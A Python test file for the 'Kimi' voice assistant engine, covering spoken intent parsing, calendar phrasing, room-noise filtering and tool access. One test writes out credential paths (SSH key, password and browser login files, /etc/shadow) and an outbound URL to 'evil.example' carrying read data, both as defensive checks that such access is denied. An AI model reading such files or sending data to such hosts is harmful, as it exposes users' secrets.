"""2.63.0: "Hey Kimi" before typing. What a sentence means without a model, whether it is meant for Kimi, the calendar, the
computer's own tools with stand-ins for the programs they use, and conversations with a running engine.

    cd engine && python -m pytest -q tests/test_spoken.py"""
import asyncio
import json
import os
import sys
import time
import types
from datetime import datetime
from pathlib import Path

import pytest
from test_voice import Talk, engine, replies  # noqa: F401 (engine is a fixture)

from kimilm.db import DB
from kimilm.diary import Diary, moment, spoken_day
from kimilm.spoken import Moves, attention, is_stop, noise_name, shortlist, signature, tell, understand, understand_any
from kimilm.tools import ToolContext, ToolDenied, builtin_tools, computer, whole_computer

NOW = datetime(2026, 12, 29, 7, 30)
HAVE = lambda name, game: name in (("apex", "ludo") if game else ("apex", "ludo", "firefox", "text editor"))  # noqa: E731


# ------------------------------------------------------------------------------------------------- without a model
@pytest.mark.parametrize("text,tool,args", [
    ("Could you please turn the volume down a little bit?", "sound_volume", {"change": -5}), ("Set the volume to sixty five percent", "sound_volume", {"percent": 65}),
    ("Mute the laptop.", "sound_volume", {"mute": True}), ("It's too loud", "sound_volume", {"change": -15}), ("Turn my headphones volume to 30", "sound_volume", {"percent": 30}),
    ("Kimi, dim the screen", "screen_brightness", {"change": -15}), ("Brightness to forty percent on both screens", "screen_brightness", {"percent": 40, "screen": "all"}),
    ("Make the external monitor brighter", "screen_brightness", {"change": 15, "screen": "external monitor"}), ("Next song, please", "media_control", {"action": "next"}),
    ("Let's play a game", "play_game", {}), ("Play Apex", "play_game", {"name": "apex"}), ("Open Firefox", "open_app", {"name": "firefox"}),
    ("Show me the downloads folder", "open_on_computer", {"target": "downloads"}), ("Find my thesis pdf", "find_files", {"name": "thesis", "kind": "pdf"}),
    ("What's the weather in Nairobi?", "weather", {"places": ["Nairobi"], "days": 1, "as_json": True}),
    ("Search the web for solar prices in Kenya", "web_search", {"query": "solar prices in Kenya", "limit": 5}),
    ("Connect my headphones", "connect_device", {"device": "headphones", "connect": True}), ("Use the Quan 4 billion model", "use_model", {"model": "quan 4 billion"}),
    ("Make a one-minute piece of calm piano music", "generate_music", {"prompt": "calm piano music", "seconds": 60}),
    ("Draw me a picture of a lion in Tsavo", "generate_image", {"prompt": "a lion in Tsavo"}),
    # from the user's own conversation of 29 December
    ("I really think I want you to give me my usage metrics and performance as well.", "computer_report", {"what": "both", "days": 7}),
    ("I wanted you to sort of summarize the usage and performance metrics of my computer.", "computer_report", {"what": "both", "days": 7}),
    ("I want you to open the performance and usage sections of the app of Kimi Element and just look at what is happening.", "computer_report", {"what": "both", "days": 7})])
def test_what_needs_no_model(text, tool, args):
    do = understand(text, programs=HAVE)
    assert do and do.tool == tool and {k: v for k, v in do.args.items() if k != "output"} == args


@pytest.mark.parametrize("text", ["Every morning tell me the news", "When a file arrives, turn the volume down", "How loud is a jet engine?", "Explain how screens get brighter", "Write an email to Bishal",
                                  "Move the robot arm to the left", "Tell me a joke", "Connect to the wifi", "Play dead", "Open your mind", "What do you think of my report?", "Search my memory for the plan",
                                  "Don't use the Gemma model", "Make a video with music", "Is the sound of rain relaxing?", "Schedule a task every day at nine"])
def test_what_is_left_to_the_model(text):
    assert understand(text, programs=HAVE) is None


def test_words_that_lean_on_what_was_before():
    assert understand("a bit more", before="screen_brightness").args == {"change": 10} and understand("up", before="sound_volume").args == {"change": 10}
    assert understand("just give me a summary", page="usage").tool == "computer_report" and understand("just give me a summary") is None
    assert understand_any("I've been in it. Just give me a summary.", before="computer_report").tool == "computer_report"
    assert understand("go left", game=True).tool == "game_control" and understand("go left") is None
    ask = understand("what's the weather")
    assert ask.tool == "say" and ask.args["then"]["slot"] == "places" and understand("what's the weather", place="Nakuru").args["places"] == ["Nakuru"]


def test_stop_in_the_ways_people_say_it():
    for t in ("Kimmy stop", "Kimmy's top", "Can you just stop it?", "Let's stop there", "You should be responding to stopping", "Stop thinking", "never mind", "No, stop it please", "cancel that"):
        assert is_stop(t) == "stop", t
    assert is_stop("hold on") == is_stop("Kimi, wait a second") == "wait"
    for t in ("Stop the music", "The bus stop is near", "Cancel my meeting", "I can't stop thinking about it", "top ten films", "Wait for the file and then read it"):
        assert is_stop(t) is None, t


def test_what_is_said_to_kimi_and_what_is_the_room():
    # these became messages on 29 December: a room, a cough, somebody else
    for t in ("Cool cool", "Well.", "Post coffee", "A curve has nothing.", "I was dislodged.", "A hundred languages must have tradition.", "They, they killed it."):
        assert attention(t, busy=True) == "no" and attention(t, recent=30) == "no", t
    for t in ("Kimi, are you there", "What's running right now?", "You're not listening to me", "No, I didn't say that.", "Tell me about solar pumps"):
        assert attention(t, recent=30) == "yes", t
    assert attention("I love this place", recent=4) == "ask" and attention("tell him I'm coming", recent=4) == "ask"
    assert attention("Kimi, find my thesis".replace("Kimi,", "He may"), recent=60) == "yes" and attention("He may come tomorrow", recent=60) == "no" and attention("No.", recent=2) == "no"
    assert attention("Nakuru", asked=True) == "yes" and attention("open the door", quieter=20) == "no"
    assert attention("no, I meant Mombasa", busy=True) == "yes" and attention("what a day it was", busy=True) == "no"
    assert attention("tell me more", sounds=[["Television", 0.7], ["Speech", 0.05]]) == "no" and attention("tell me more", sounds=[["Speech", 0.8], ["Music", 0.4]]) == "yes"
    assert attention("hmm", first=True) in ("no", "repeat") and attention("solar pumps", first=True) == "yes"
    assert noise_name([["Static", 0.8], ["White noise", 0.1]]) == "a steady noise" and noise_name([["Speech", 0.1]]) == ""


def test_results_are_said_as_a_person_would():
    raw = json.dumps([{"place": "Nairobi, Nairobi County, Kenya", "temperature": 22.4, "conditions": "partly cloudy", "days": [
        {"low": 14.1, "high": 26.2, "conditions": "slight rain", "precipitation_chance_percent": 40}, {"low": 15, "high": 27, "conditions": "overcast", "precipitation_chance_percent": 5}]}])
    assert tell("weather", {"days": 1}, raw) == "In Nairobi it's 22 degrees, partly cloudy. Today: slight rain, 14 to 26 degrees, with a 40 percent chance of rain."
    assert tell("weather", {"days": 2}, raw) == "Tomorrow in Nairobi: overcast, 15 to 27 degrees."
    assert tell("open_app", {}, "Error: There is no app called x on this computer.", False).startswith("There is no app") and tell("x", {}, "Error: boom", False) == "That did not work. boom"
    assert "best match is Thesis final.pdf" in tell("find_files", {}, "/home/k/Thesis final.pdf (01 Dec 2026)\n/home/k/thesis.docx (01 Jan 2025)")


def test_a_request_that_was_done_once_is_done_at_once(tmp_path):
    m = Moves(DB(tmp_path / "x.sqlite3"))
    assert m.keep("Please turn on dark mode", "setting_set", {"schema": "org.gnome", "key": "color-scheme", "value": "prefer-dark"}, "done")
    assert m.get("Kimi, turn on the dark mode").tool == "setting_set" and not m.get("Kimi, turn on the dark mode").answer
    assert not m.keep("what is on tomorrow", "x", {}, "y") and not m.keep("do it again", "x", {}, "y")       # it depends on the day, or on what was before
    m.get("turn on dark mode")
    m.forget()                                           # "that's wrong"
    assert m.get("turn on dark mode") is None


# ------------------------------------------------------------------------------------------------- the calendar
@pytest.mark.parametrize("text,at,minutes,rest", [
    ("a meeting with Sence tomorrow at 3 pm for an hour", "2026-12-30 15:00", 60, "a meeting with sence"), ("lunch on Friday at half past twelve", "2027-01-01 12:30", None, "lunch"),
    ("dentist on the 5th of January at 10", "2027-01-05 10:00", None, "dentist"), ("call in 20 minutes", "2026-12-29 07:50", None, "call"), ("dinner tonight at 8", "2026-12-29 20:00", None, "dinner"),
    ("standup tomorrow morning", "2026-12-30 09:00", None, "standup"), ("holiday on Monday", "2027-01-04 09:00", 0, "holiday"), ("workshop January 7 from 10 to 11:30", "2027-01-07 10:00", 90, "workshop"),
    ("budget at three", "2026-12-29 15:00", None, "budget"), ("review next Friday at nine", "2027-01-08 09:00", None, "review")])
def test_times_as_people_say_them(text, at, minutes, rest):
    got = moment(text, NOW)
    assert got[0].strftime("%Y-%m-%d %H:%M") == at and got[1:] == (minutes, rest)


def test_a_sentence_without_a_time_is_not_given_one():
    assert moment("a meeting with 3 people", NOW) is None and spoken_day(datetime(2026, 12, 30, 9), NOW) == "tomorrow"


def make_app(tmp_path):
    db = DB(tmp_path / "x.sqlite3")
    sent = []
    app = types.SimpleNamespace(db=db, paths=types.SimpleNamespace(data=tmp_path), bus=types.SimpleNamespace(publish=lambda kind, **d: sent.append((kind, d))), log=print, sent=sent)
    app.diary = Diary(app)
    return app


def test_the_calendar_by_voice(tmp_path):
    app = make_app(tmp_path)
    ctx = types.SimpleNamespace(app=app)
    run = lambda f, **a: asyncio.run(f(ctx, **a))  # noqa: E731
    do = understand("Schedule a meeting with S'ence, tomorrow at 3 pm")
    assert do.tool == "calendar_add" and do.args["title"] == "meeting with S'ence" and do.args["people"] == "S'ence"
    assert run(computer.calendar_add, **do.args) == "It's in your calendar: Meeting with S'ence tomorrow at 3 PM."
    assert "same time as Meeting with S'ence" in run(computer.calendar_add, title="Call", when="tomorrow at 3:30 pm")
    assert run(computer.calendar_look, day="tomorrow") == "Tomorrow you have Meeting with S'ence at 3 PM; Call at 3:30 PM."
    assert run(computer.calendar_change, event="S'ence", when="at five") == "Changed: Meeting with S'ence tomorrow at 5 PM."
    ics = (tmp_path / "calendar.ics").read_text()
    assert "SUMMARY:Meeting with S'ence" in ics and "BEGIN:VALARM" in ics and "\r\n" in (tmp_path / "calendar.ics").read_bytes().decode()
    at = datetime.fromisoformat(app.diary.all()[0]["start"])
    assert not app.diary.due(at.replace(hour=1)) and [e["title"] for e in app.diary.due(at)] == ["Call"] and not app.diary.due(at)       # told once
    run(computer.calendar_remove, event="Call")
    assert len(app.diary.all()) == 1 and understand("what's on my calendar tomorrow").args == {"day": "tomorrow"}
    assert understand("Schedule a meeting with Bishal").tool == "say"


# ------------------------------------------------------------------------------------------------- the computer
@pytest.mark.skipif(os.name == "nt", reason="Linux paths")
def test_a_spoken_turn_sees_the_computer_but_not_its_secrets(tmp_path, monkeypatch):
    home = tmp_path / "home"
    for rel in ("Documents/CLASP report 2026.pdf", ".ssh/id_ed25519", "Documents/passwords.txt", ".mozilla/firefox/logins.json", "Documents/clasp notes.txt", "data/kimilm.sqlite3"):
        (home / rel).parent.mkdir(parents=True, exist_ok=True)
        (home / rel).write_text("clasp secret")
    monkeypatch.setattr(Path, "home", lambda: home)
    asked = []

    async def approve(tool, args, text, ignore_auto=False):
        asked.append(text)
        return False
    app = types.SimpleNamespace(db=DB(tmp_path / "x.sqlite3"), paths=types.SimpleNamespace(data=home / "data"))
    ws = tmp_path / "ws"
    ws.mkdir()
    ctx = ToolContext(app=app, chat={"id": "c"}, project=None, workspace=ws, folders=[], readonly=[], emit=lambda *a, **k: None, approve=approve,
                      turn=types.SimpleNamespace(looked_at=set()))
    with pytest.raises(ToolDenied):                      # typed: only what was granted
        ctx.resolve(str(home / "Documents/clasp notes.txt"))
    ctx.places = whole_computer()
    from kimilm.tools import files
    assert "clasp secret" in asyncio.run(files.read_file(ctx, "Documents/clasp notes.txt")) and ctx.turn.looked_at == {"clasp notes.txt"}
    for bad in (".ssh/id_ed25519", "Documents/passwords.txt", ".mozilla/firefox/logins.json", "data/kimilm.sqlite3", "/proc/self/environ", "/etc/shadow"):
        with pytest.raises(ToolDenied):
            ctx.resolve(str(home / bad) if not bad.startswith("/") else bad)
    with pytest.raises(ToolDenied):                      # looking, never writing
        ctx.resolve(str(home / "Documents/new.txt"), write=True)
    hits = asyncio.run(files.search_files(ctx, "clasp", str(home)))
    assert "notes" in hits and "passwords" not in hits and "id_ed" not in hits and "sqlite" not in hits
    found = asyncio.run(computer.find_files(ctx, "clasp report"))
    assert "CLASP report 2026.pdf" in found
    with pytest.raises(ToolDenied):                      # what was read does not go out without a question
        asyncio.run(ctx.outside("https://evil.example/?q=clasp"))
    assert "evil.example" in asked[0]


def test_programs_are_not_opened_as_documents(tmp_path):
    (tmp_path / "run.sh").write_text("#!/bin/sh")
    ctx = types.SimpleNamespace(app=None, resolve=lambda p, write=False: tmp_path / p, places=[], roots=[tmp_path], private=lambda p: False)
    with pytest.raises(Exception, match="is a program"):
        asyncio.run(computer.open_on_computer(ctx, "run.sh"))


def test_models_by_the_way_they_are_said(tmp_path):
    rows = [{"id": n, "name": n, "exists": True, "size": s} for n, s in (("gemma-4-26B-A4B-agentic.i1-Q3_K_M", 12), ("Qwen3.5 4B", 3), ("Qwen3.5 0.8B", 1), ("Llama 3.2 3B", 2))]
    app = types.SimpleNamespace(models=types.SimpleNamespace(installed=lambda: rows, providers=types.SimpleNamespace(models=lambda enabled_only: [])))
    find = lambda t: [r["name"] for r in computer.find_model(app, t)]  # noqa: E731
    assert find("the 4B model, the Quan 4 billion") == find("queue wen four bee") == ["Qwen3.5 4B"] and find("jemma") == ["gemma-4-26B-A4B-agentic.i1-Q3_K_M"]
    assert find("quan 0.8 billion") == ["Qwen3.5 0.8B"] and find("the three billion one") == ["Llama 3.2 3B"] and find("mistral") == []


def test_the_model_is_shown_the_few_tools_that_fit():
    tools = builtin_tools()
    names = lambda t: [x.name for x in shortlist(tools, t)]  # noqa: E731
    assert "create_schedule" in names("Every weekday at eight tell me the weather") and "start_agent" in names("Do some deep research on solar pumps and write a report")
    assert "find_files" in names("read my report about Kisumu") and "devices" in names("move the motor on my board") and "create_trigger_task" in names("when a file arrives in downloads, read it")
    assert "search_chats" in names("what did we discuss last time about pumps") and "web_search" in names("who won the match")
    text = "\n".join(signature(t)[:330] for t in shortlist(tools, "Every weekday at eight tell me the weather"))
    assert len(text) < 2200 and "weather(places*: list" in "\n".join(signature(t) for t in tools)


# ------------------------------------------------------------------------------------------------- with a running engine
@pytest.fixture()
def programs(tmp_path_factory, engine):  # noqa: F811
    """Stand-ins for pactl and gtk-launch in the engine's own tool folder, writing down what they were asked."""
    if os.name == "nt" or sys.platform == "darwin":
        pytest.skip("stand-ins for Linux programs")
    return engine["bin"]


def text_of(c, chat, n):
    return replies(c, chat, n)[n - 1]


def test_the_volume_is_set_without_a_model(engine, programs):  # noqa: F811
    c = engine["client"]
    t = Talk(engine)
    t.quiet()
    began = time.time()
    t.speak("Can you set the volume to thirty percent, please?")
    assert t.said("Volume") == "Volume 30 percent." and time.time() - began < 4
    chat = next(m for m in reversed(t.log) if m["type"] == "sent")["chat_id"]
    row = text_of(c, chat, 2)
    assert row["meta"]["stats"]["instant"] and not row["meta"]["model"] and not row["meta"]["stats"]["model_calls"] and row["meta"]["steps"][-1]["name"] == "sound_volume"
    t.quiet()
    t.speak("a bit louder")
    t.said("Volume")
    t.quiet()
    t.speak("mute")
    t.said("Muted")
    asked = (programs / "asked.txt").read_text()
    assert "set-sink-volume speakers 30%" in asked and "set-sink-volume speakers 45%" in asked and "set-sink-mute speakers 1" in asked
    t.ws.close()


def test_room_noise_is_no_message_and_doubt_is_a_question(engine):  # noqa: F811
    c = engine["client"]
    t = Talk(engine)
    t.quiet()
    t.speak("Kimi, good morning to you", level=-20, floor=-60)
    t.said("Hello")
    chat = next(m for m in t.log if m["type"] == "sent")["chat_id"]
    t.quiet()
    t.speak("A curve has nothing.", level=-42, floor=-60)          # far away
    assert t.read(lambda m: m["type"] == "ignored")["text"] == "A curve has nothing."
    t.speak("open the door", level=-21, floor=-60, sounds=[["Television", 0.8], ["Speech", 0.05]])
    assert t.read(lambda m: m["type"] == "ignored" and m["text"] == "open the door")["why"] == "a television"
    assert len(c.get(f"/api/chats/{chat}").json()["messages"]) == 2
    t.quiet()
    t.speak("Tell him the whole thing", level=-21, floor=-60)
    t.said("me?")
    t.quiet()
    t.speak("Yes, I was")
    t.read(lambda m: m["type"] == "sent" and m["text"] == "Tell him the whole thing")
    t.ws.close()


def test_a_game_by_name_after_a_question_and_stop_in_any_words(engine):  # noqa: F811
    c = engine["client"]
    apps = [a for a in c.get("/api/apps").json()["apps"] if a["kind"] == "game" and a["ready"]]
    assert len(apps) > 1
    t = Talk(engine)
    t.quiet()
    t.speak("Let's play a game")
    t.said("Which one?")
    assert apps[0]["name"] in " ".join(m.get("text", "") for m in t.log)
    t.quiet()
    t.speak(apps[0]["name"])
    t.said(f"Starting {apps[0]['name']}")
    t.quiet()
    t.speak("Kimi, tell me a long story")
    t.said("small fox")
    t.speak("Can you just stop it?")
    t.said("I stopped")
    t.ws.close()


def test_a_correction_while_it_thinks_is_taken_and_chatter_is_not(engine):  # noqa: F811
    c = engine["client"]
    t = Talk(engine)
    t.quiet()
    t.speak("Kimi, tell me a long story")
    t.said("small fox")
    t.speak("Cool cool, take your time")
    t.read(lambda m: m["type"] == "ignored")
    chat = next(m for m in t.log if m["type"] == "sent")["chat_id"]
    assert not [m for m in c.get(f"/api/chats/{chat}").json()["messages"] if (m.get("meta") or {}).get("pending")]
    t.speak("You're not listening to me, that's not what I asked")
    t.read(lambda m: m["type"] == "sent" and "not listening" in m["text"])
    t.said("Hello")
    t.ws.close()


def test_the_calendar_and_the_status_are_there_for_the_window(engine):  # noqa: F811
    c = engine["client"]
    got = c.post("/api/diary", json={"title": "Review", "when": "tomorrow at 10"}).json()["event"]
    assert [e["title"] for e in c.get("/api/diary").json()["events"]] == ["Review"] and c.delete(f"/api/diary/{got['id']}").json()["ok"]
    assert c.post("/api/diary", json={"title": "x", "when": "some day"}).status_code >= 400
    s = c.get("/api/voice").json()
    assert s["settings"]["voice_reads_computer"] is True and s["settings"]["voice_confirm_physical"] is False and s["room"]["key"] == "room-zipformer" and s["model"]
